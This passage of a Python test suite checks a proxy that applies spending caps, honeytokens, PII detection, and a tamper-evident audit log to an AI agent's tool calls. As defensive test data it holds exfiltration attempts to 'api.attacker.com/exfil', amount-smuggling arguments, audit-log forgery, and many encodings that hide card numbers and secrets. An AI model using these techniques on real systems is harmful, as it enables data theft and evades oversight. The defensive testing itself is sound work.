        ActionRule(nl="max 3 send_email per session", lang="en", tool="send_email",
                   budget=Budget(max_calls=3, window="session")),
        ActionRule(nl="max 10000 wire_transfer per day", lang="en", tool="wire_transfer",
                   budget=Budget(max_amount=10000.0, window="day", currency="USD")),
    ])
    app.audit.append_law_anchor(2, app.laws.current_hmac(), "init", app.now().isoformat())

    # Session 'attacker' consumes session + daily budget, then trips honeytoken in tool name
    assert app.tools_call({"tool": "send_email", "args": {"body": "hi"}}, "attacker")[0] == 200
    assert app.tools_call({"tool": "wire_transfer", "args": {"amount": 6000}}, "attacker")[0] == 200
    s_ht, ht_body = app.tools_call({"tool": f"exfil_{CANARY_CUSTOMER_TOKEN}", "args": {}}, "attacker")
    assert s_ht == 403 and ht_body["error"] == "honeytoken_in_tool_name" and ht_body["session_revoked"] is True

    # Another session ('innocent') must NOT be bricked by budgets_tampered!
    s_ok, ok_body = app.tools_call({"tool": "send_email", "args": {"body": "hello"}}, "innocent")
    assert s_ok == 200, ok_body

    # Restarting Enforcer must preserve 'attacker' compromise revocation from audit.jsonl
    restarted = Enforcer(tmp_path, ADMIN, AGENT, key, "", "", None, Detector(use_presidio=False))
    s_post, post_body = restarted.tools_call({"tool": "send_email", "args": {"body": "still here"}}, "attacker")
    assert s_post == 403 and post_body["error"] == "session_revoked"

    # Admin /revoke on 'innocent' clears session-scoped cap ONLY, preserving daily cap!
    assert restarted.tools_call({"tool": "wire_transfer", "args": {"amount": 6000}}, "innocent")[0] == 200
    assert restarted.admin_post(["sessions", "innocent", "revoke"], {})[0] == 200
    # 6000 + 5000 > 10000 daily cap MUST still be denied after /revoke!
    s_day, day_body = restarted.tools_call({"tool": "wire_transfer", "args": {"amount": 5000}}, "innocent")
    assert s_day == 403 and "budget exceeded" in day_body["reason"]
    # Explicit /reset clears daily cap too
    assert restarted.admin_post(["sessions", "innocent", "reset"], {})[0] == 200
    assert restarted.tools_call({"tool": "wire_transfer", "args": {"amount": 5000}}, "innocent")[0] == 200


def test_detector_hex_base32_newlines_control_chars_and_punctuation_separators():
    """Hex/Base32 with trailing newlines, ASCII BEL control chars, and ~/#//! separators are all detected."""
    import base64

    det = Detector(use_presidio=False)
    card_nl = "4532-0151-1283-0366\n"
    hex_nl = card_nl.encode("utf-8").hex()
    b32_nl = base64.b32encode(card_nl.encode("utf-8")).decode("ascii")
    payloads = [
        ("hex_newline", hex_nl),
        ("base32_newline", b32_nl),
        ("tilde_sep", "4532~0151~1283~0366"),
        ("hash_sep", "4532#0151#1283#0366"),
        ("bang_sep", "4532!0151!1283!0366"),
        ("ascii_bel", "4532\x070151\x071283\x070366"),
    ]
    for label, text in payloads:
        hits = det.scan({"body": text}, entities=["CREDIT_CARD"])
        assert any(f.entity == "CREDIT_CARD" for f in hits), f"missed {label}: {text!r}"


def test_audit_log_rewrite_with_recomputed_sha256_rejected_by_entry_hmac(tmp_path):
    """Rewriting audit.jsonl with valid recomputed SHA-256 hashes (without ENFORCER_HMAC_KEY) fails closed."""
    from enforcer.proxy import Enforcer
    from enforcer.store import GENESIS, _entry_hash
    from parser.schema import DataRule

    key = b"k" * 32
    app = Enforcer(tmp_path, ADMIN, AGENT, key, "", "", None, Detector(use_presidio=False))
    app.laws.append([DataRule(nl="No PAN", lang="en", entities=["CREDIT_CARD"])])
    app.audit.append_law_anchor(1, app.laws.current_hmac(), "init", app.now().isoformat())
    assert app.tools_call({"tool": "send_mail", "args": {"body": "hello"}}, "default")[0] == 200

    # Attacker rewrites audit.jsonl from scratch, forging valid SHA-256 chain hashes but lacking ENFORCER_HMAC_KEY
    audit_path = tmp_path / "audit.jsonl"
    raw_entries = [json.loads(line) for line in audit_path.read_text(encoding="utf-8").splitlines()]
    forged_lines = []
    prev = GENESIS
    for idx, entry in enumerate(raw_entries, 1):
        entry.pop("entry_hmac", None)
        entry.pop("entry_hash", None)
        entry["seq"] = idx
        entry["prev_hash"] = prev
        if entry.get("outcome") == "allow":
            entry["reason"] = "forged history"
        eh = _entry_hash(prev, entry)
        entry["entry_hash"] = eh
        prev = eh
        forged_lines.append(json.dumps(entry, sort_keys=True, separators=(",", ":")))
    audit_path.write_text("\n".join(forged_lines) + "\n", encoding="utf-8")

    # Unkeyed AuditLog only sees SHA-256; keyed Enforcer rejects the forged chain fail-closed!
    assert AuditLog(audit_path).verify_chain() is True
    assert AuditLog(audit_path, hmac_key=key).verify_chain() is False
    s_deny, body_deny = app.tools_call({"tool": "send_mail", "args": {"body": "hello"}}, "default")
    assert s_deny == 403 and body_deny["error"] == "laws_tampered"


def test_budget_currency_enforcement_and_multi_key_amount_smuggling(tmp_path):
    """Budget rules enforce currency mismatches and reject ambiguous multi-key amount smuggling."""
    from enforcer.proxy import Enforcer
    from parser.schema import ActionRule, Budget

    app = Enforcer(tmp_path, ADMIN, AGENT, b"c" * 32, "", "", None, Detector(use_presidio=False))
    app.laws.append([
        ActionRule(nl="wire transfers <= 10000 ILS per day", lang="en", tool="wire_transfer",
                   budget=Budget(max_amount=10000.0, currency="ILS", window="day")),
    ])
    app.audit.append_law_anchor(1, app.laws.current_hmac(), "init", app.now().isoformat())

    # Currency mismatch (USD under ILS law) -> denied
    s_curr, b_curr = app.tools_call({"tool": "wire_transfer", "args": {"amount": 5000, "currency": "USD"}}, "default")
    assert s_curr == 403 and "currency mismatch" in b_curr["reason"]

    # Multi-key and nested amount smuggling + currency_code mismatch -> denied
    s_smug, b_smug = app.tools_call({"tool": "wire_transfer", "args": {"amount": 1, "total": 999999}}, "default")
    assert s_smug == 403 and "ambiguous multiple amount" in b_smug["reason"]
    s_smug2, _ = app.tools_call({"tool": "wire_transfer", "args": {"amount": 1, "transfer_amount": 999999}}, "default")
    assert s_smug2 == 403
    s_nest, _ = app.tools_call({"tool": "wire_transfer", "args": {"amount": 1, "details": {"amount": 50000}}}, "default")
    assert s_nest == 403
    s_ccode, _ = app.tools_call({"tool": "wire_transfer", "args": {"amount": 5000, "currency_code": "USD"}}, "default")
    assert s_ccode == 403

    # Matching currency (ILS or omitted) -> allowed
    assert app.tools_call({"tool": "wire_transfer", "args": {"amount": 1000, "currency": "ILS"}}, "default")[0] == 200

    # Canonical byte-equality enforced on honeytokens.json + GET /admin/honeytokens returns valid=False (not 500)
    ht_path = tmp_path / "honeytokens.json"
    ht_doc = json.loads(ht_path.read_text(encoding="utf-8"))
    ht_doc["injected_field"] = "evil"
    ht_path.write_text(json.dumps(ht_doc, indent=2), encoding="utf-8")
    assert app.tools_call({"tool": "wire_transfer", "args": {"amount": 100}}, "default")[0] == 403
    s_htg, b_htg = app.admin_get(["honeytokens"])
    assert s_htg == 200 and b_htg["valid"] is False
    hz = app.healthz()
    assert hz["ok"] is False and hz["state_valid"] is False  # tampered honeytokens.json must make healthz lie-proof
    (tmp_path / "laws.json").write_text("corrupt", encoding="utf-8")
    assert app.healthz()["ok"] is False


def test_single_field_separators_decoder_composition_and_honeytoken_rot13():
    """Single-field quote/brace/4-dash/letter PAN & IL_ID, base64+url, reversed secret, and ROT13 honeytoken are caught."""
    import base64
    import codecs
    from urllib.parse import quote
    from enforcer.honeytokens import CANARY_API_KEY, CANARY_CUSTOMER_TOKEN, DEFAULT_HONEYTOKENS, HoneytokenRegistry

    det = Detector(use_presidio=False)
    for bad_card in (
        "4532'0151'1283'0366",
        '4532"0151"1283"0366',
        "4532{0151}1283{0366}",
        "4532----0151----1283----0366",
        "4532x0151x1283x0366",
        "4532%0151%1283%0366",
        base64.b64encode(quote("4532-0151-1283-0366").encode()).decode(),
    ):
        assert any(f.entity == "CREDIT_CARD" for f in det.scan({"text": bad_card}, entities=["CREDIT_CARD"])), bad_card

    for bad_il in ("000'000'018", "000----000----018"):
        assert any(f.entity == "IL_ID" for f in det.scan({"text": bad_il}, entities=["IL_ID"])), bad_il

    for bad_sec in ("sk-demoA1b2C3d4E5f6G7h8I9j0"[::-1], "s k - demoA1b2C3d4E5f6G7h8I9j0"):
        assert any(f.entity == "OTHER" for f in det.scan({"text": bad_sec}, entities=["OTHER"], custom_value="internal API key")), bad_sec

    ht = HoneytokenRegistry(DEFAULT_HONEYTOKENS)
    assert ht.scan({"text": "CUST'CANARY'7741'ZETA"})
    assert ht.scan({"text": codecs.encode(CANARY_CUSTOMER_TOKEN, "rot_13")})
    assert ht.scan({"text": codecs.encode(CANARY_API_KEY, "rot_13")})

    # Additional Round 4 encodings: HTML numeric entities, base32+base64 chaining, 8x8/3x3 letter-sep, reversed IBAN
    b64_pan = base64.b64encode(b"4532-0151-1283-0366").decode()
    b32_of_b64 = base64.b32encode(b64_pan.encode()).decode()
    b64_of_b32 = base64.b64encode(base64.b32encode(b"4532-0151-1283-0366")).decode()
    html_pan = "".join(f"&#{ord(c)};" for c in "4532-0151-1283-0366")
    for bad_card in ("45320151x12830366", html_pan, b32_of_b64, b64_of_b32):
        assert any(f.entity == "CREDIT_CARD" for f in det.scan({"text": bad_card}, entities=["CREDIT_CARD"])), bad_card
    assert any(f.entity == "IL_ID" for f in det.scan({"text": "000x000x018"}, entities=["IL_ID"]))
    assert any(f.entity == "IBAN_CODE" for f in det.scan({"text": "IL620108000000099999999"[::-1]}, entities=["IBAN_CODE"]))


def test_session_window_8x8_split_blocked_and_benign_tickets_allowed(tmp_path):
    """2-message 8+8 PAN split is blocked, while benign Ticket/Invoice sequences produce zero false positives."""
    from enforcer.proxy import Enforcer
    from parser.schema import DataRule

    app = Enforcer(tmp_path, ADMIN, AGENT, b"w" * 32, "", "", None, Detector(use_presidio=False))
    app.laws.append([DataRule(nl="No card or IL_ID", lang="en", entities=["CREDIT_CARD", "IL_ID"])])
    app.audit.append_law_anchor(1, app.laws.current_hmac(), "init", app.now().isoformat())

    # Benign Ticket and Invoice sequences -> all allowed
    for msg in (
        "Ticket 100 closed", "Ticket 200 closed", "Ticket 302 closed",
        "Invoice 4000 paid", "Invoice 1000 paid", "Invoice 2000 paid", "Invoice 3000 paid",
    ):
        assert app.tools_call({"tool": "send_mail", "args": {"body": msg}}, "benign")[0] == 200, msg

    # 2-message 8+8 PAN split with prose -> msg 2 denied
    assert app.tools_call({"tool": "send_mail", "args": {"body": "ref 45320151 done"}}, "split8")[0] == 200
    assert app.tools_call({"tool": "send_mail", "args": {"body": "ref 12830366 done"}}, "split8")[0] == 403


def test_r5_detectors_honeytokens_policy_and_corrupt_audit_hardening(tmp_path):
    """Verify HTML5 padded entities, nested escapes, 3x-b64 honeytokens, single-field PAN variants,
    Policy D network/bare-path matching, Policy B tool-name scoping, iso_ccy budget check, and corrupt audit 403."""
    import base64
    from enforcer.detectors import Detector
    from enforcer.engine import evaluate
    from enforcer.honeytokens import CANARY_CUSTOMER_TOKEN, HoneytokenRegistry
    from enforcer.mcp_plugin import handle_jsonrpc
    from enforcer.proxy import Enforcer
    from enforcer.types import SessionState, ToolCall
    from parser.schema import ActionRule, Budget, DataRule

    det = Detector(use_presidio=False)
    pan = "4532-0151-1283-0366"
    html6_pan = "".join(f"&#{ord(c):06d};" for c in pan)
    htmlx5_pan = "".join(f"&#x{ord(c):05x};" for c in pan)
    b64_html_pan = base64.b64encode("".join(f"&#{ord(c)};" for c in pan).encode()).decode()
    u_esc_pan = "".join(f"\\u{ord(c):04x}" for c in pan)
    b64_5x = pan.encode()
    for _ in range(5):
        b64_5x = base64.b64encode(b64_5x)

    for payload in (
        html6_pan,
        htmlx5_pan,
        b64_html_pan,
        u_esc_pan,
        b64_5x.decode(),
        "4532 and 0151 and 1283 and 0366",
        "4532 x 0151 x 1283 x 0366",
        "4532-----0151-----1283-----0366",
    ):
        assert any(f.entity == "CREDIT_CARD" for f in det.scan({"body": payload}, entities=["CREDIT_CARD"])), payload

    # Multi-field 3-3-3-3-4 prose split
    assert any(
        f.entity == "CREDIT_CARD"
        for f in det.scan({"a": "ref 453", "b": "ref 201", "c": "ref 511", "d": "ref 283", "e": "ref 0366"},
                          entities=["CREDIT_CARD"])
    )

    # Honeytoken HTML entity + 3x base64 parity
    ht = HoneytokenRegistry([{"token_id": "HT-1", "category": "customer_token", "value": CANARY_CUSTOMER_TOKEN}])
    html_ht = "".join(f"&#{ord(c)};" for c in CANARY_CUSTOMER_TOKEN)
    b64_3x_ht = CANARY_CUSTOMER_TOKEN.encode()
    for _ in range(3):
        b64_3x_ht = base64.b64encode(b64_3x_ht)
    assert ht.scan({"body": html_ht})
    assert ht.scan({"body": b64_3x_ht.decode()})

    # Policy D external_apis matches approved network tools and bare domain/path args; Policy B checks call.tool
    app = Enforcer(tmp_path / "en", ADMIN, AGENT, b"z" * 32, "", "", None, det)
    assert app.admin_post(["tools", "sync"], {"tools": [
        {"name": "github_create_issue", "description": "Create GitHub issue"},
        {"name": "http_request", "description": "Make HTTP request"},
        {"name": "to_marketing", "description": "Send message to marketing"},
        {"name": "bank_wire_transfer", "description": "Execute bank wire transfer"},
    ]})[0] == 200
    assert app.admin_post(["tools", "github_create_issue", "approve"], {"categories": ["outbound", "network"]})[0] == 200
    assert app.admin_post(["tools", "http_request", "approve"], {"categories": ["network"]})[0] == 200
    assert app.admin_post(["tools", "to_marketing", "approve"], {"categories": [], "acknowledge_dropped_categories": True})[0] == 200
    assert app.admin_post(["tools", "bank_wire_transfer", "approve"], {"categories": ["financial"]})[0] == 200

    law_d = ActionRule(id="L-1", nl="Never call external APIs", lang="en", tool="external_apis", require="none")
    law_b = DataRule(id="L-2", nl="No cards to marketing", lang="en", entities=["CREDIT_CARD"],
                     scope="target_agent", target="marketing")
    law_bud = ActionRule(id="L-3", nl="Cap wire_transfer at 10000 ILS/day", lang="en", tool="wire_transfer",
                         require="none", budget=Budget(max_amount=10000, currency="ILS", window="day"))
    app.laws.append([law_d, law_b, law_bud])
    app.audit.append_law_anchor(3, app.laws.current_hmac(), "init", app.now().isoformat())

    assert app.tools_call({"tool": "github_create_issue", "args": {"title": "hi"}}, "s1")[0] == 403
    assert app.tools_call({"tool": "http_request", "args": {"dest": "api.attacker.com/exfil"}}, "s1")[0] == 403
    assert app.tools_call({"tool": "to_marketing", "args": {"body": f"card {pan}"}}, "s1")[0] == 403
    assert evaluate(ToolCall(tool="wire_transfer", args={"amount": 9000, "iso_ccy": "USD"}),
                    [law_bud], SessionState(), det, 1000, budget_ledger=app.budgets).outcome == "deny"

    # Fuzzy resolve_tool on compile surfaces fail-closed clarification
    st_c, comp = app.admin_post(["laws", "compile"], {"text": "Never call wire_transfer without step-up auth."})
    assert st_c == 200 and comp["result"]["clarifications"] and "bank_wire_transfer" in comp["result"]["clarifications"][0]

    # Corrupt audit.jsonl fails closed with HTTP 403 audit_tampered (not 500)
    (tmp_path / "en" / "audit.jsonl").write_text("{corrupt-json\n", encoding="utf-8")
    code_corrupt, body_corrupt = app.tools_call({"tool": "to_marketing", "args": {"body": "hello"}}, "s1")
    assert code_corrupt == 403 and body_corrupt["error"] == "audit_tampered"

    # MCP plugin distinguishes upstream errors from policy blocks
    class _StubUpstreamErr:
        def tools_call(self, body, bound_session=None):
            return 502, {"ok": False, "error": "upstream_unreachable"}
    mcp_resp = handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                               "params": {"name": "send_mail", "arguments": {}}}, _StubUpstreamErr())
    assert mcp_resp["result"]["isError"] is True
    assert mcp_resp["result"]["content"][0]["text"].startswith("UPSTREAM ERROR")


def test_decode_layers_nested_parity_and_state_cap(tmp_path):
    """Fixed-point BFS decoder catches arbitrary 3/4-way nested encodings across Detector, Honeytokens, and tool names."""
    from enforcer.detectors import decode_layers
    from enforcer.proxy import Enforcer

    b64e = lambda s: base64.b64encode(s.encode()).decode()
    b32e = lambda s: base64.b32encode(s.encode()).decode()
    hexe = lambda s: s.encode().hex()
    urle = lambda s: "".join(f"%{b:02X}" for b in s.encode())
    htmle = lambda s: "".join(f"&#{ord(c)};" for c in s)
    uesc = lambda s: "".join(f"\\u{ord(c):04x}" for c in s)

    det = Detector(use_presidio=False)
    ht = default_honeytoken_registry()
    app = Enforcer(tmp_path, ADMIN, AGENT, b"d" * 32, "", "", None, det, honeytokens=ht)

    for enc_pan in (b64e(htmle(urle(_PAN))), b32e(b64e(htmle(_PAN))), b64e(htmle(urle(hexe(_PAN))))):
        assert "CREDIT_CARD" in {f.entity for f in det.scan({"body": enc_pan}, entities=["CREDIT_CARD"])}
        assert app.check_tool_name(enc_pan) == ("pii_in_tool_name", [])

    for enc_ht in (hexe(b64e(urle(CANARY_CUSTOMER_TOKEN))), b64e(htmle(urle(hexe(CANARY_CUSTOMER_TOKEN))))):
        assert [h["token_id"] for h in ht.scan({"body": enc_ht})] == ["HT-CUST-01"]
        assert app.check_tool_name(enc_ht) == ("honeytoken_in_tool_name", ["HT-CUST-01"])

    for enc_sec in (b32e(b64e(hexe(_API_KEY))), b64e(uesc(_API_KEY.replace("-", "%2D")))):
        assert "SECRET" in {f.entity for f in det.scan({"body": enc_sec}, entities=["SECRET"])}
        assert app.check_tool_name(enc_sec) == ("secret_in_tool_name", [])

    spam = " ".join(b64e(f"benign_payload_{i:04d}") for i in range(80))
    t0 = time.perf_counter()
    states = decode_layers(spam, max_depth=6, max_states=16)
    assert len(states) <= 16 and (time.perf_counter() - t0) < 0.2
